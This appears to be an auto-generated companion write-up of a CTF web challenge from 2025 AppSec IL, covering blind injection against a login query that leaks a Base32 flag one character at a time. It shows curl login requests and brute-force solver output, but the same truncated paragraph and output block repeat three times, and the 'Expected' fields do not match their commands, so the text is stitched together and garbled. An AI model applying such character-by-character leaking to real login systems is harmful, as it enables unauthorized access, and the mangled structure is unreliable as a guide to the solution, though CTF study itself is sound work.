# Revenge of the Directory

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-227C9DE51ECBCF8A`
> Repository: Dvd848/CTFs
> Original path: 2025_AppSec-IL/Revenge_of_the_Directory.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2025_AppSec-IL/Revenge_of_the_Directory.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2025 AppSec IL
**Difficulty:** 

## Description

who needs credentials when you can bend the directory to your will? Abuse the app to exfiltrate the flag and make the system regret denying you access! You’ll need to complete the OUtbreak challenge before this one. The application sources were attached. Click to view sources

## Concept

who needs credentials when you can bend the directory to your will? Abuse the app to exfiltrate the flag and make the system regret denying you access! You’ll need to complete the OUtbreak challenge before this one. The application sources were attached. Click to view sources

## Objective

Reproduce the documented solution for Revenge of the Directory and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, python, file, docker

## Phases

### exploitation: Solution

This is the follow-up for OUtbreak. Let's start by trying the trick that allowed us to login there: It still works, but this time the flag is hidden *elsewhere* - in the description of DaGoat's entry (encoded as Base32). While we can control (to some extent) the query in authenticate_user, we can't control what it returns - we can't actually have it return the flag. However, what we *can* do is craft a query that leaks the (base32 encoded) flag character by character. For example, to leak the fi

```bash
┌──(user@kali3)-[/media/sf_CTFs/appsec/Revenge_of_the_directory]
└─$ curl 'https://revenge-of-the-directory.appsecil.ctf.today/login' \
  -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-raw 'username=DaGoat&password=<REDACTED_SECRET>' -s | grep DaGoat -A 3
        Welcome, DaGoat!
        (Or a stranger?)
        You have successfully logged in.
        Just in case any unauthorized individuals are sneaking around... I've hidden the flag in the description.
```

**Expected:** ┌──(user@kali3)-[/media/sf_CTFs/appsec/Revenge_of_the_directory]
└─$ python3 solve.py
...
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH23
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH24
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH25
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH26
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH27
[!] No match found for next character. Assuming flag is complete.
[🏁] Base32 Flag: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH2

### exploitation: Solution (command 2)

This is the follow-up for OUtbreak. Let's start by trying the trick that allowed us to login there: It still works, but this time the flag is hidden *elsewhere* - in the description of DaGoat's entry (encoded as Base32). While we can control (to some extent) the query in authenticate_user, we can't control what it returns - we can't actually have it return the flag. However, what we *can* do is craft a query that leaks the (base32 encoded) flag character by character. For example, to leak the fi

```bash
┌──(user@kali3)-[/media/sf_CTFs/appsec/Revenge_of_the_directory]
└─$ curl 'https://revenge-of-the-directory.appsecil.ctf.today/login' \
  -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-raw 'username=DaGoat&password=<REDACTED_SECRET>' -s | grep Welcome
```

**Expected:** ┌──(user@kali3)-[/media/sf_CTFs/appsec/Revenge_of_the_directory]
└─$ python3 solve.py
...
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH23
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH24
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH25
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH26
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH27
[!] No match found for next character. Assuming flag is complete.
[🏁] Base32 Flag: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH2

### exploitation: Solution (command 3)

This is the follow-up for OUtbreak. Let's start by trying the trick that allowed us to login there: It still works, but this time the flag is hidden *elsewhere* - in the description of DaGoat's entry (encoded as Base32). While we can control (to some extent) the query in authenticate_user, we can't control what it returns - we can't actually have it return the flag. However, what we *can* do is craft a query that leaks the (base32 encoded) flag character by character. For example, to leak the fi

```bash
┌──(user@kali3)-[/media/sf_CTFs/appsec/Revenge_of_the_directory]
└─$ curl 'https://revenge-of-the-directory.appsecil.ctf.today/login' \
  -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-raw 'username=DaGoat&password=<REDACTED_SECRET>' -s | grep Welcome
    Welcome
        Welcome, DaGoat!
```

**Expected:** ┌──(user@kali3)-[/media/sf_CTFs/appsec/Revenge_of_the_directory]
└─$ python3 solve.py
...
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH23
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH24
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH25
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH26
[*] Trying: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH27
[!] No match found for next character. Assuming flag is complete.
[🏁] Base32 Flag: IFYHAU3FMMWUSTD3GVRXEMTQOQYWSTTHL52DAX3FPBTGY2LUOI2HIZK7GFJV6M3WNFWH2

## Source

- Repository: `Dvd848/CTFs`
- Path: `2025_AppSec-IL/Revenge_of_the_Directory.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2025_AppSec-IL/Revenge_of_the_Directory.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
